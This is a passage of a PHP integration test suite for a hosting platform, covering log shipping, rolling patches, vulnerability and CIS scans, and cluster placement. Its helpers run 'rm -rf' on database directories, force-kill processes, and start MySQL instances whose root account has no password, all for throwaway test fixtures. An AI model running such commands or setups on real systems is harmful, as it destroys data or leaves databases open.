                $by[$chk['key']] = $chk;
            }
        }
        assert_same('fail', $by['sites_compromised']['status']);
        assert_same('fail', $by['security_events']['status']);
    } finally {
        @unlink($file);
        @unlink($state);
        $db->query('UPDATE sites SET compromised_at = NULL, compromised_reason = NULL');
        $db->query('DELETE FROM security_events');
        foreach (['localhost', '127.0.0.1'] as $h) {
            Itest::$root->exec("DROP USER IF EXISTS '" . \ManageHost\Security\Canaries::dbUser((int) $site['id']) . "'@'{$h}'");
        }
    }
});

test('integration: a server\'s logs reach the control server as written, where it can\'t touch them, and are archived to the bucket', function () {
    $db = Itest::$db;
    $dir = sys_get_temp_dir() . '/mh-itest-logs-' . bin2hex(random_bytes(3));
    mkdir($dir);
    $db->query('DELETE FROM log_chunks');
    try {
        [$nodeDb] = itest_agent();
        $shipper = new \ManageHost\Security\LogShipper($nodeDb, 2, false, "{$dir}/state.json", fn () => ['auth' => "{$dir}/auth.log"]);
        file_put_contents("{$dir}/auth.log", "Dec 11 10:00:00 n2 sshd[1]: before\n");
        $t = time();
        assert_same(1, $shipper->ship($t), 'a heartbeat first');
        file_put_contents("{$dir}/auth.log", "Dec 11 10:01:00 n2 sshd[2]: Accepted publickey for root from 203.0.113.5\n", FILE_APPEND);
        assert_same(1, $shipper->ship($t + 1));
        $row = $db->first("SELECT * FROM log_chunks WHERE server_id = 2 AND source = 'auth'");
        assert_true(str_contains((string) gzdecode((string) $row['gz']), 'Accepted publickey'));

        // What a server sent is out of its reach.
        assert_throws(PDOException::class, fn () => $nodeDb->query('SELECT * FROM log_chunks'));
        assert_throws(PDOException::class, fn () => $nodeDb->query('DELETE FROM log_chunks WHERE server_id = 2'));
        assert_throws(PDOException::class, fn () => $nodeDb->query("UPDATE log_chunks SET gz = '' WHERE server_id = 2"));
        assert_throws(PDOException::class, fn () => $nodeDb->insert('log_chunks', ['server_id' => 1, 'source' => 'auth', 'line_count' => 1, 'bytes' => 1, 'gz' => gzencode("x\n"), 'sha256' => hash('sha256', "x\n"), 'first_at' => gmdate('Y-m-d H:i:s')]), 'nor can it pose as another server');

        assert_true(strtotime(\ManageHost\Security\LogArchive::lastSeen($db, 2) . ' UTC') >= $t, 'server 2 is sending');
        if (!getenv('MH_TEST_S3')) {
            echo "    (archive skipped: set MH_TEST_S3)\n";
            return;
        }
        $s3 = \ManageHost\Backup\S3Client::fromConfig((array) Config::get('backups.s3'));
        $archive = \ManageHost\Security\LogArchive::fromConfig($db, $s3);
        assert_same(0, $archive->run(), 'not an hour old yet');
        assert_true($archive->run(null, true) >= 1);
        $a = $db->first("SELECT * FROM log_archives WHERE server_id = 2 ORDER BY id DESC");
        assert_same(['done', '1', 2], [$a['status'], (string) $a['encrypted'], (int) $a['chunks']], (string) $a['error']);
        assert_true(str_contains((string) $a['storage_key'], '/logs/server-2/'), (string) $a['storage_key']);
        assert_same(0, (int) $db->scalar('SELECT COUNT(*) FROM log_chunks WHERE server_id = 2'), 'cleared once in the bucket');
        assert_same((int) $a['size_bytes'], $s3->head((string) $a['storage_key']));

        // More arrives; fetch reads the archive and what's waiting, in order.
        file_put_contents("{$dir}/auth.log", "Dec 11 10:02:00 n2 sudo: deploy : COMMAND=/bin/ls\n", FILE_APPEND);
        assert_same(1, $shipper->ship($t + 2));
        $got = [];
        $n = $archive->fetch(2, $t - 60, $t + 60, null, function (string $source, string $line) use (&$got) {
            $got[] = "{$source}: {$line}";
        });
        assert_same(2, $n);
        assert_true(str_contains($got[0], 'Accepted publickey') && str_contains($got[1], 'COMMAND=/bin/ls'), implode(' | ', $got));
        assert_same(0, $archive->fetch(2, $t - 60, $t + 60, 'site:*', fn () => null), 'filtered by source');
        assert_true(\ManageHost\Security\LogArchive::lastSeen($db, 2) !== null);

        // Past retention the archive goes from the bucket too.
        $db->query('UPDATE log_archives SET last_at = ? WHERE id = ?', [gmdate('Y-m-d H:i:s', time() - 400 * 86400), $a['id']]);
        assert_same(1, $archive->prune());
        assert_same(null, $s3->head((string) $a['storage_key']));
    } finally {
        array_map('unlink', glob("{$dir}/*") ?: []);
        rmdir($dir);
        $db->query('DELETE FROM log_chunks');
    }
});

/** Server 2's agent (same machine, its own restricted database account). */
function itest_agent(): array
{
    $password = 'node2-test-password-' . bin2hex(random_bytes(4));
    (new \ManageHost\Nodes\NodeAccess(Itest::$root, 'managehost_itest'))->apply(2, '127.0.0.1', $password);
    $db = \ManageHost\Core\Database::connect('127.0.0.1', 3306, 'managehost_itest_node_2', 'mh_node_2', $password, null, ['ssl_ca' => '/srv/mh-test/keys/control-ca.pem']);
    return [$db, new \ManageHost\Provisioning\Worker($db, new \ManageHost\Services\JobQueue($db), new AptTestSystem(), null, Itest::$root, 2, false)];
}

function itest_as_node2(callable $fn): mixed
{
    $control = Config::all();
    Config::set(Config::merge($control, ['node' => ['server_id' => 2, 'role' => 'node'], 'paths' => ['node_key' => '/srv/mh-test/keys/node2.key']]));
    try {
        return $fn();
    } finally {
        Config::set($control);
    }
}

/** Run control, server 1 and server 2 until nothing is left (delays skipped). */
function itest_cluster_work(\ManageHost\Provisioning\Worker $agent, ?\ManageHost\Provisioning\Worker $control = null): void
{
    $control ??= Itest::$worker;
    for ($round = 0; $round < 100; $round++) {
        Itest::$db->query("UPDATE jobs SET run_after = NULL WHERE status = 'queued'");
        $did = false;
        while ($job = $control->claim()) {
            ob_start(); $control->process($job); ob_end_clean(); $did = true;
        }
        $did = itest_as_node2(function () use ($agent, $did) {
            while ($job = $agent->claim()) {
                ob_start(); $agent->process($job); ob_end_clean(); $did = true;
            }
            return $did;
        }) || $did;
        if (!$did) {
            return;
        }
    }
    throw new TestFailure('cluster jobs did not settle');
}

test('integration: rolling patches drain highly available sites, wait for reboots and follow the weekly window', function () {
    $db = Itest::$db;
    [, $agent] = itest_agent();
    $control = new \ManageHost\Provisioning\Worker($db, Itest::$queue, new AptTestSystem(), Itest::$cf->client(), Itest::$root, 1, true);
    $ha = $db->first("SELECT * FROM sites WHERE domain = 'bob-ha.test'");
    $zone = $db->first('SELECT * FROM zones WHERE id = ?', [$ha['zone_id']]);
    $aRecords = fn () => array_values(array_map(fn ($r) => $r['content'], array_filter(Itest::$cf->records[$zone['cf_zone_id']], fn ($r) => $r['name'] === 'bob-ha.test' && $r['type'] === 'A')));

    // Update check on server 2 through its restricted account.
    $db->update('servers', ['updates_checked_at' => null], 'id = 2');
    itest_as_node2(fn () => null);
    (new \ManageHost\Provisioning\Patching($db, Itest::$queue, new AptTestSystem()))->schedule();
    assert_same(1, (int) $db->scalar("SELECT COUNT(*) FROM jobs WHERE type = 'server.patch_check' AND server_id = 2 AND status = 'queued'"));
    itest_cluster_work($agent, $control);
    $s2 = $db->first('SELECT * FROM servers WHERE id = 2');
    assert_same([2, 1], [(int) $s2['pending_updates'], (int) $s2['security_updates']]);

    // Rolling patch of server 2: drained from DNS while patching, back afterwards.
    AptTestSystem::$ran = [];
    Itest::$queue->dispatch('server.patch_rolling', ['server_id' => 2, 'mode' => 'security', 'trigger' => 'manual', 'reboot' => true, 'queue' => []], 1);
    while ($job = $control->claim()) {
        ob_start(); $control->process($job); ob_end_clean();
    }
    assert_same(['0', 'patching'], [(string) $db->scalar('SELECT in_rotation FROM site_placements WHERE site_id = ? AND server_id = 2', [$ha['id']]), $db->scalar('SELECT rotation_hold FROM site_placements WHERE site_id = ? AND server_id = 2', [$ha['id']])]);
    assert_same(['192.0.2.10'], $aRecords(), 'traffic only goes to server 1 while server 2 is patched');
    assert_true($db->scalar("SELECT run_after FROM jobs WHERE type = 'server.patch' AND status = 'queued'") !== null, 'patching waits for in-flight requests');
    assert_throws(\ManageHost\Provisioning\DeferJob::class, fn () => (new \ManageHost\Provisioning\Patching($db, Itest::$queue, new AptTestSystem()))->planRolling(1, 'security', 'manual', null), 'one server at a time');
    itest_cluster_work($agent, $control);
    $run = $db->first('SELECT * FROM patch_runs WHERE server_id = 2 ORDER BY id DESC LIMIT 1');
    assert_same(['done', 'openssl', 1], [$run['status'], $run['packages'], (int) $run['package_count']]);
    assert_true(in_array('apt-get -y -q -o Dpkg::Options::=--force-confdef -o Dpkg::Options::=--force-confold install --only-upgrade openssl', AptTestSystem::$ran, true), implode("\n", AptTestSystem::$ran));
    assert_same('1', (string) $db->scalar('SELECT in_rotation FROM site_placements WHERE site_id = ? AND server_id = 2', [$ha['id']]));
    $records = $aRecords();
    sort($records);
    assert_same(['192.0.2.10', '192.0.2.20'], $records, 'server 2 back in rotation');

    // A reboot: the server stays drained until it has booted again and is heartbeating.
    $patching = new \ManageHost\Provisioning\Patching($db, Itest::$queue, new AptTestSystem());
    $db->update('site_placements', ['in_rotation' => 0, 'rotation_hold' => 'patching'], 'site_id = ? AND server_id = 2', [$ha['id']]);
    $runId = $db->insert('patch_runs', ['server_id' => 2, 'mode' => 'all', 'trigger_type' => 'manual', 'status' => 'waiting', 'reboot' => 1, 'rebooted' => 1, 'started_at' => gmdate('Y-m-d H:i:s')]);
    $patchJob = Itest::$queue->dispatch('server.patch', ['patch_run_id' => $runId], null, null, null, 2);
    $db->update('jobs', ['status' => 'done', 'finished_at' => gmdate('Y-m-d H:i:s', time() - 30)], 'id = ?', [$patchJob]);
    $db->update('servers', ['booted_at' => gmdate('Y-m-d H:i:s', time() - 86400), 'last_seen_at' => gmdate('Y-m-d H:i:s')], 'id = 2');
    assert_throws(\ManageHost\Provisioning\DeferJob::class, fn () => $patching->finish(['patch_run_id' => $runId, 'queue' => []], null), 'still rebooting');
    assert_same('0', (string) $db->scalar('SELECT in_rotation FROM site_placements WHERE site_id = ? AND server_id = 2', [$ha['id']]));
    $db->update('servers', ['booted_at' => gmdate('Y-m-d H:i:s', time() - 5)], 'id = 2');
    $patching->finish(['patch_run_id' => $runId, 'queue' => []], null);
    assert_same('done', $db->scalar('SELECT status FROM patch_runs WHERE id = ?', [$runId]));
    assert_same('1', (string) $db->scalar('SELECT in_rotation FROM site_placements WHERE site_id = ? AND server_id = 2', [$ha['id']]));
    itest_cluster_work($agent, $control);

    // The weekly window.
    $db->update('servers', ['auto_patch' => 'security', 'patch_day' => (int) gmdate('w'), 'patch_hour' => (int) gmdate('G'), 'updates_checked_at' => gmdate('Y-m-d H:i:s')], 'id = 2');
    $db->update('servers', ['auto_patch' => 'off'], 'id = 1');
    $patching->schedule();
    $job = $db->first("SELECT * FROM jobs WHERE type = 'server.patch_rolling' AND status = 'queued'");
    assert_true($job !== null && json_decode($job['payload'], true)['trigger'] === 'schedule');
    $patching->schedule();
    assert_same(1, (int) $db->scalar("SELECT COUNT(*) FROM jobs WHERE type = 'server.patch_rolling' AND status = 'queued'"), 'not queued twice');
    itest_cluster_work($agent, $control);
    $db->update('patch_runs', ['started_at' => gmdate('Y-m-d H:i:s')], "server_id = 2 AND trigger_type = 'schedule'");
    $patching->schedule();
    assert_same(0, (int) $db->scalar("SELECT COUNT(*) FROM jobs WHERE type = 'server.patch_rolling' AND status = 'queued'"), 'once per window');
    $db->update('servers', ['auto_patch' => 'off'], 'id = 2');
});

test('integration: a vulnerability scan checks every server\'s packages, the sites\' dependencies and the network', function () {
    $db = Itest::$db;
    $saved = Config::all();
    $base = '/srv/mh-test/vulnscan-' . bin2hex(random_bytes(3));
    Config::set(Config::merge($saved, [
        'paths' => ['vulnscan' => $base],
        'security' => ['scan_ports' => '22,80,443,3306,5099', 'scan_expected_ports' => [22, 80, 443, 3306]],
    ]));
    // A site with a dependency that has published advisories.
    $alice = $db->first("SELECT s.* FROM sites s JOIN site_placements p ON p.site_id = s.id WHERE p.server_id = 1 AND s.system_user IS NOT NULL AND s.status = 'active' ORDER BY s.id LIMIT 1");
    $home = \ManageHost\Provisioning\Paths::siteHome((string) $alice['system_user']);
    $dir = is_link("{$home}/current") ? "{$home}/current" : (is_dir("{$home}/public") ? "{$home}/public" : $home);
    $hadLock = is_file("{$dir}/composer.lock");
    if (!$hadLock) {
        file_put_contents("{$dir}/composer.json", '{"require":{"guzzlehttp/guzzle":"7.4.0"}}');
        file_put_contents("{$dir}/composer.lock", '{"_readme":[],"content-hash":"x","packages":[{"name":"guzzlehttp/guzzle","version":"7.4.0","type":"library"}],"packages-dev":[],"aliases":[],"minimum-stability":"stable","stability-flags":[],"prefer-stable":false,"prefer-lowest":false,"platform":[],"platform-dev":[],"plugin-api-version":"2.6.0"}');
    }
    // Something listening that the platform doesn't use.
    $listener = proc_open([PHP_BINARY, '-S', '127.0.0.1:5099', '-t', '/tmp'], [['file', '/dev/null', 'r'], ['file', '/dev/null', 'w'], ['file', '/dev/null', 'w']], $pipes);
    usleep(300000);
    try {
        [$nodeDb, $agent] = itest_agent();
        $control = new \ManageHost\Provisioning\Worker($db, Itest::$queue, new AptTestSystem(), Itest::$cf->client(), Itest::$root, 1, true);
        $id = \ManageHost\Security\VulnScan::start($db, Itest::$queue, 'manual', (int) Itest::$admin['id']);
        assert_throws(\ManageHost\Provisioning\ProvisioningException::class, fn () => \ManageHost\Security\VulnScan::start($db, Itest::$queue, 'manual', null), 'one scan at a time');
        $servers = array_map('intval', array_column($db->all('SELECT server_id FROM vuln_scan_hosts WHERE scan_id = ? ORDER BY server_id', [$id]), 'server_id'));
        assert_true(in_array(1, $servers, true) && in_array(2, $servers, true), 'every server is scanned');

        // A node writes only its own findings, for its own sites.
        assert_throws(PDOException::class, fn () => $nodeDb->insert('vuln_findings', ['scan_id' => $id, 'server_id' => 1, 'kind' => 'package', 'severity' => 'low', 'ref' => 'x', 'title' => 'x']), 'not another server\'s');
        assert_throws(PDOException::class, fn () => $nodeDb->insert('vuln_findings', ['scan_id' => $id, 'server_id' => 2, 'site_id' => (int) $alice['id'], 'kind' => 'dependency', 'severity' => 'low', 'ref' => 'x', 'title' => 'x']), 'not for a site it doesn\'t host');
        assert_throws(PDOException::class, fn () => $nodeDb->query("UPDATE vuln_scans SET critical = 0 WHERE id = {$id}"), 'nor the scan\'s totals');

        itest_cluster_work($agent, $control);
        $scan = $db->first('SELECT * FROM vuln_scans WHERE id = ?', [$id]);
        assert_same('done', $scan['status'], (string) $scan['error']);
        foreach ($db->all('SELECT * FROM vuln_scan_hosts WHERE scan_id = ?', [$id]) as $h) {
            assert_same('done', $h['status'], "server {$h['server_id']}: {$h['detail']}");
            assert_true($h['advisories'] !== null, 'packages were checked against Ubuntu\'s notices');
        }
        $deps = $db->all("SELECT * FROM vuln_findings WHERE scan_id = ? AND kind = 'dependency' AND site_id = ?", [$id, $alice['id']]);
        assert_true($deps !== [], 'guzzle 7.4.0 has published advisories');
        assert_true(str_contains($deps[0]['title'], 'guzzlehttp/guzzle') && str_contains((string) $deps[0]['fix'], 'composer update'));
        $port = $db->first("SELECT * FROM vuln_findings WHERE scan_id = ? AND kind = 'network' AND ref = 'port 5099'", [$id]);
        assert_true($port !== null, 'the unexpected listener is reported');
        assert_same('medium', $port['severity']);
        assert_same(0, (int) $db->scalar("SELECT COUNT(*) FROM vuln_findings WHERE scan_id = ? AND kind = 'network' AND ref = 'port 3306'", [$id]), 'expected ports are fine');
        $total = (int) $db->scalar('SELECT COUNT(*) FROM vuln_findings WHERE scan_id = ?', [$id]);
        assert_same($total, (int) $scan['critical'] + (int) $scan['high'] + (int) $scan['medium'] + (int) $scan['low'], 'totals add up');

        // The checkup and the schedule.
        $byKey = array_column(array_merge(...array_column((new \ManageHost\Security\Checkup($db))->run()['sections'], 'checks')), null, 'key');
        assert_same((int) $scan['critical'] + (int) $scan['high'] > 0 ? 'fail' : 'ok', $byKey['vuln_scan']['status']);
        assert_same(null, \ManageHost\Security\VulnScan::startIfDue($db, Itest::$queue), 'not due again for a month');
        $db->query('UPDATE vuln_scans SET started_at = started_at - INTERVAL 40 DAY WHERE id = ?', [$id]);
        $next = \ManageHost\Security\VulnScan::startIfDue($db, Itest::$queue);
        assert_true($next !== null, 'due after 30 days');
        assert_same('schedule', $db->scalar('SELECT trigger_type FROM vuln_scans WHERE id = ?', [$next]));
        $db->query("DELETE FROM jobs WHERE type LIKE 'vulnscan.%' AND status = 'queued'");
        $db->query('DELETE FROM vuln_scans WHERE id = ?', [$next]);
    } finally {
        proc_terminate($listener);
        if (isset($id)) {
            $db->query('DELETE FROM vuln_scans WHERE id = ?', [$id]); // later tests expect no open security alerts
        }
        if (!$hadLock) {
            @unlink("{$dir}/composer.json");
            @unlink("{$dir}/composer.lock");
        }
        Config::set($saved);
        exec('rm -rf ' . escapeshellarg($base));
    }
});

test('integration: a CIS scan measures every server read-only and spots rules that start failing', function () {
    $db = Itest::$db;
    $saved = Config::all();
    $base = '/srv/mh-test/cis-' . bin2hex(random_bytes(3));
    Config::set(Config::merge($saved, ['paths' => ['cis' => $base]]));
    $sshd = hash_file('sha256', '/etc/ssh/sshd_config');
    try {
        [$nodeDb, $agent] = itest_agent();
        $control = new \ManageHost\Provisioning\Worker($db, Itest::$queue, new AptTestSystem(), Itest::$cf->client(), Itest::$root, 1, true);
        $id = \ManageHost\Security\CisScan::start($db, Itest::$queue, 'manual', (int) Itest::$admin['id']);
        assert_throws(\ManageHost\Provisioning\ProvisioningException::class, fn () => \ManageHost\Security\CisScan::start($db, Itest::$queue, 'manual', null), 'one scan at a time');
        $servers = array_map('intval', array_column($db->all('SELECT server_id FROM cis_scan_hosts WHERE scan_id = ? ORDER BY server_id', [$id]), 'server_id'));
        assert_true(in_array(1, $servers, true) && in_array(2, $servers, true), 'every server is measured');

        // A node writes only its own results.
        assert_throws(PDOException::class, fn () => $nodeDb->insert('cis_failures', ['scan_id' => $id, 'server_id' => 1, 'rule' => 'x', 'title' => 'x']), 'not another server\'s');
        assert_throws(PDOException::class, fn () => $nodeDb->query("UPDATE cis_scan_hosts SET new_failures = 0 WHERE scan_id = {$id}"), 'nor the comparison');
        assert_throws(PDOException::class, fn () => $nodeDb->query("UPDATE cis_scans SET status = 'done' WHERE id = {$id}"), 'nor the scan');

        itest_cluster_work($agent, $control);
        $scan = $db->first('SELECT * FROM cis_scans WHERE id = ?', [$id]);
        assert_same('done', $scan['status'], (string) $scan['error']);
        foreach ($db->all('SELECT * FROM cis_scan_hosts WHERE scan_id = ?', [$id]) as $h) {
            assert_same('done', $h['status'], "server {$h['server_id']}: {$h['detail']}");
            assert_true((int) $h['passed'] > 50 && $h['score'] !== null, "server {$h['server_id']} has a score: {$h['detail']}");
            assert_same((int) $h['failed'], (int) $db->scalar("SELECT COUNT(*) FROM cis_failures WHERE scan_id = ? AND server_id = ? AND result = 'fail'", [$id, $h['server_id']]), 'every failure is listed');
            assert_same(null, $h['new_failures'], 'the first scan is the baseline');
        }
        assert_same($sshd, hash_file('sha256', '/etc/ssh/sshd_config'), 'nothing was changed');
        $list = \ManageHost\Security\CisScan::workingList($db, $id);
        assert_true($list !== [] && isset(\ManageHost\Security\CisScan::PHASES[$list[0]['phase']]));

        // The next scan: one rule fixed, one newly failing.
        $next = $db->insert('cis_scans', ['status' => 'running', 'trigger_type' => 'manual', 'started_at' => gmdate('Y-m-d H:i:s')]);
        $h = $db->first('SELECT * FROM cis_scan_hosts WHERE scan_id = ? AND server_id = 2', [$id]);
        $db->insert('cis_scan_hosts', ['scan_id' => $next, 'server_id' => 2] + array_intersect_key($h, array_flip(['status', 'os', 'passed', 'failed', 'other', 'score', 'detail', 'finished_at'])));
        $fails = $db->all("SELECT rule, result, severity, cis_ref, title FROM cis_failures WHERE scan_id = ? AND server_id = 2 AND result = 'fail' ORDER BY rule", [$id]);
        assert_true(count($fails) > 1);
        array_shift($fails);
        $fails[] = ['rule' => 'sshd_set_max_auth_tries', 'result' => 'fail', 'severity' => 'medium', 'cis_ref' => '5.1.16', 'title' => 'Set SSH authentication attempt limit'];
        foreach ($fails as $f) {
            $db->insert('cis_failures', ['scan_id' => $next, 'server_id' => 2] + $f);
        }
        (new \ManageHost\Security\CisScan($db, new TestSystem()))->finish($next);
        $h = $db->first('SELECT * FROM cis_scan_hosts WHERE scan_id = ? AND server_id = 2', [$next]);
        assert_same([1, 1], [(int) $h['new_failures'], (int) $h['fixed']]);
        $alerts = (new \ManageHost\Alerts\Alerts($db))->events(time());
        assert_true((bool) array_filter($alerts, static fn ($a) => str_starts_with((string) $a['key'], "cisscan:{$next}:2")), 'a rule that starts failing is raised');

        // The schedule.
        assert_same(null, \ManageHost\Security\CisScan::startIfDue($db, Itest::$queue), 'not due again for a week');
        $db->query('UPDATE cis_scans SET started_at = started_at - INTERVAL 8 DAY');
        $due = \ManageHost\Security\CisScan::startIfDue($db, Itest::$queue);
        assert_true($due !== null, 'due after 7 days');
        assert_same('schedule', $db->scalar('SELECT trigger_type FROM cis_scans WHERE id = ?', [$due]));
        $db->query("DELETE FROM jobs WHERE type LIKE 'cisscan.%' AND status = 'queued'");
    } finally {
        $db->query('DELETE FROM cis_scans'); // later tests expect no open security alerts
        Config::set($saved);
        exec('rm -rf ' . escapeshellarg($base));
    }
});

test('integration: adding a server to a live site installs and deploys it before it takes traffic; removing drains first', function () {
    $db = Itest::$db;
    [, $agent] = itest_agent();
    $site = $db->first("SELECT * FROM sites WHERE domain = 'bob-app.test'");
    $zone = $db->first('SELECT * FROM zones WHERE id = ?', [$site['zone_id']]);
    $aRecords = function () use ($zone) {
        $r = array_values(array_map(fn ($r) => $r['content'], array_filter(Itest::$cf->records[$zone['cf_zone_id']], fn ($r) => $r['name'] === 'bob-app.test' && $r['type'] === 'A')));
        sort($r);
        return $r;
    };
    $clusters = new \ManageHost\Provisioning\Clusters($db, Itest::$queue, new TestSystem(), Itest::$cf->client());
    assert_throws(\ManageHost\Provisioning\ProvisioningException::class, fn () => $clusters->addPlacement((int) $db->scalar("SELECT id FROM sites WHERE domain = 'bob-ha.test'"), 2, null), 'already there');
    $db->update('servers', ['user_id' => Itest::$alice['id']], 'id = 2');
    assert_throws(\ManageHost\Provisioning\ProvisioningException::class, fn () => $clusters->addPlacement((int) $site['id'], 2, null), 'dedicated to someone else');
    $db->update('servers', ['user_id' => null], 'id = 2');
    $oldCert = $site['cf_cert_id'];
    $deploymentsBefore = (int) $db->scalar('SELECT COUNT(*) FROM deployments WHERE site_id = ?', [$site['id']]);

    Itest::$queue->dispatch('site.placement_add', ['site_id' => (int) $site['id'], 'server_id' => 2], 1, (int) $site['id']);
    while ($job = Itest::$worker->claim()) {
        ob_start(); Itest::$worker->process($job); ob_end_clean();
        if ($job['type'] === 'site.placement_add') {
            break;
        }
    }
    assert_same(['0', 'joining'], [(string) $db->scalar('SELECT in_rotation FROM site_placements WHERE site_id = ? AND server_id = 2', [$site['id']]), $db->scalar('SELECT rotation_hold FROM site_placements WHERE site_id = ? AND server_id = 2', [$site['id']])]);
    assert_same('site.install', $db->scalar("SELECT type FROM jobs WHERE site_id = ? AND server_id = 2 AND status = 'queued'", [$site['id']]));
    assert_same(['192.0.2.10'], $aRecords(), 'no traffic before it is ready');

    itest_cluster_work($agent);
    $placement = $db->first('SELECT * FROM site_placements WHERE site_id = ? AND server_id = 2', [$site['id']]);
    $site = $db->first('SELECT * FROM sites WHERE id = ?', [$site['id']]);
    assert_same(['active', 1, null], [$placement['status'], (int) $placement['in_rotation'], $placement['rotation_hold']], (string) $db->scalar("SELECT log FROM jobs WHERE site_id = ? AND status = 'failed' ORDER BY id DESC LIMIT 1", [$site['id']]));
    assert_same($deploymentsBefore + 1, (int) $db->scalar('SELECT COUNT(*) FROM deployments WHERE site_id = ?', [$site['id']]), 'the live commit was redeployed everywhere');
    assert_same($site['current_release'], $placement['release_id'], 'server 2 runs the live release');
    assert_true($site['cf_cert_id'] !== $oldCert && Itest::$cf->certificates[$oldCert]['revoked'], 'new certificate everywhere, old one revoked');
    assert_same(['192.0.2.10', '192.0.2.20'], $aRecords(), 'both servers now take traffic');
    assert_true((int) $db->scalar("SELECT COUNT(*) FROM jobs WHERE site_id = ? AND type = 'site.write_env' AND server_id = 2 AND status = 'done'", [$site['id']]) >= 1, 'environment published to the new server');
    // Its databases aren't clustered: every server reaches them through the same local endpoint.
    $dbServer = $db->scalar("SELECT MIN(d.server_id) FROM `databases` d JOIN servers s ON s.id = d.server_id WHERE d.site_id = ? AND s.db_cluster_id IS NULL", [$site['id']]);
    if ($dbServer !== null) {
        $port = \ManageHost\Provisioning\DbProxy::serverPort((int) $dbServer);
        $env = $db->first("SELECT GROUP_CONCAT(CONCAT(name, '=', value) ORDER BY name) AS e FROM site_env WHERE site_id = ? AND name IN ('DB_HOST','DB_PORT')", [$site['id']])['e'];
        assert_same("DB_HOST=127.0.0.1,DB_PORT={$port}", $env, 'a stable local endpoint');
        foreach ([1, 2] as $sid) {
            $ends = json_decode((string) $db->scalar('SELECT db_endpoints FROM servers WHERE id = ?', [$sid]), true) ?: [];
            $mine = array_values(array_filter($ends, fn ($f) => (int) ($f['server_id'] ?? 0) === (int) $dbServer));
            assert_same(1, count($mine), "server {$sid} has the endpoint: " . json_encode($ends));
            assert_same($sid === (int) $dbServer ? '127.0.0.1' : true, $sid === (int) $dbServer ? $mine[0]['host'] : filter_var($mine[0]['host'], FILTER_VALIDATE_IP) !== false && $mine[0]['host'] !== '127.0.0.1');
        }
        assert_true(str_contains(\ManageHost\Provisioning\DbProxy::render($mine), "bind 127.0.0.1:{$port}") && !str_contains(\ManageHost\Provisioning\DbProxy::render($mine), 'check'), 'no health checks on a single database server');
        fwrite(STDERR, "  (standalone endpoint checked for database server {$dbServer})\n");
    }

    // Removing: the first server can't go; others are drained before anything is deleted.
    assert_throws(\ManageHost\Provisioning\ProvisioningException::class, fn () => $clusters->removePlacement((int) $site['id'], 1, null));
    $clusters->removePlacement((int) $site['id'], 2, null);
    if ($dbServer !== null) {
        assert_same((string) $port, $db->scalar("SELECT value FROM site_env WHERE site_id = ? AND name = 'DB_PORT'", [$site['id']]), 'kept on one server again, so scaling never changes its settings');
    }
    assert_same(['192.0.2.10'], $aRecords(), 'drained from DNS immediately');
    $uninstall = $db->first("SELECT * FROM jobs WHERE type = 'site.uninstall' AND server_id = 2 AND status = 'queued'");
    assert_true($uninstall !== null && $uninstall['run_after'] !== null, 'removal waits for in-flight requests');
    // (Not run here: server 2 shares this test machine with server 1.)
    $db->query('DELETE FROM jobs WHERE id = ?', [$uninstall['id']]);
    $db->query('DELETE FROM site_placements WHERE site_id = ? AND server_id = 2', [$site['id']]);
});

/** A throwaway MySQL instance (n = 2, 3 …) on port 3305+n, under mysqld_safe so clone can restart it. */
function itest_mysql(int $n, bool $fresh = false): string
{
    $sock = "/run/mysqld{$n}/mysqld.sock";
    if ($fresh) {
        itest_mysql_stop($n);
        exec("rm -rf /srv/mysql{$n}");
    }
    if (!is_dir("/srv/mysql{$n}/mysql")) {
        exec("install -d -o mysql -g mysql /srv/mysql{$n} /run/mysqld{$n} /var/log/mysql{$n}");
        exec("install -o mysql -g mysql -m 640 /dev/null /var/log/mysql{$n}/error.log");
        exec("mysqld --initialize-insecure --datadir=/srv/mysql{$n} --user=mysql 2>&1", $o, $code);
        assert_same(0, $code, implode("\n", $o));
        file_put_contents("/srv/mysql{$n}.cnf", "[mysqld]\ndatadir=/srv/mysql{$n}\nsocket={$sock}\npid-file=/run/mysqld{$n}/mysqld.pid\nport=" . (3305 + $n)
            . "\nbind-address=127.0.0.1\nmysqlx=OFF\nserver-id={$n}\nlog-error=/var/log/mysql{$n}/error.log\nuser=mysql\n");
    }
    if (!file_exists($sock)) {
        exec("install -d -o mysql -g mysql /run/mysqld{$n}");
        exec("nohup mysqld_safe --defaults-file=/srv/mysql{$n}.cnf > /dev/null 2>&1 &");
        for ($i = 0; $i < 240 && !file_exists($sock); $i++) {
            usleep(250_000);
        }
        usleep(500_000);
    }
    assert_true(file_exists($sock), "mysql instance {$n} is running");
    return $sock;
}

function itest_mysql_stop(int $n): void
{
    // mysqld_safe ignores SIGTERM: remove the supervisor first, then stop mysqld cleanly.
    exec("pkill -9 -f 'mysqld_safe --defaults-file=/srv/mysql{$n}.cnf'");
    exec("pkill -f -- '--datadir=/srv/mysql{$n} '");
    for ($i = 0; $i < 120 && trim((string) shell_exec("pgrep -f -- '--datadir=/srv/mysql{$n} '")) !== ''; $i++) {
        usleep(250_000);
    }
    exec("pkill -9 -f -- '--datadir=/srv/mysql{$n} '");
    @unlink("/run/mysqld{$n}/mysqld.sock");
}

function itest_mysql_pdo(int $n): PDO
{
    return \ManageHost\Core\Database::connect('', 0, null, 'root', '', "/run/mysqld{$n}/mysqld.sock")->pdo();
}

/** Agent for server $id (same machine) using MySQL instance $n. */
function itest_agent_for(int $id, int $n): array
{
    $password = "node{$id}-test-password-" . bin2hex(random_bytes(4));
    (new \ManageHost\Nodes\NodeAccess(Itest::$root, 'managehost_itest'))->apply($id, '127.0.0.1', $password);
    $db = \ManageHost\Core\Database::connect('127.0.0.1', 3306, "managehost_itest_node_{$id}", "mh_node_{$id}", $password, null, ['ssl_ca' => '/srv/mh-test/keys/control-ca.pem']);
    $worker = new \ManageHost\Provisioning\Worker($db, new \ManageHost\Services\JobQueue($db), new AptTestSystem(), null, fn () => itest_mysql_pdo($n), $id, false);
    return [$db, $worker];
}

function itest_as_node(int $id, int $n, callable $fn): mixed
{
    $control = Config::all();
    Config::set(Config::merge($control, ['node' => ['server_id' => $id, 'role' => 'node', 'instance_suffix' => $id === 3 ? '-n3' : ''], 'paths' => ['node_key' => "/srv/mh-test/keys/node{$id}.key"], 'provisioner' => ['mysql_socket' => "/run/mysqld{$n}/mysqld.sock"]]));
    try {
        return $fn();
    } finally {
        Config::set($control);
    }
}

/** Control + agents [id => [n, worker]] until idle. */
function itest_ha_work(array $agents, int $rounds = 200): void
{
    for ($round = 0; $round < $rounds; $round++) {
        Itest::$db->query("UPDATE jobs SET run_after = NULL WHERE status = 'queued'");
        $did = false;
        while ($job = Itest::$worker->claim()) {
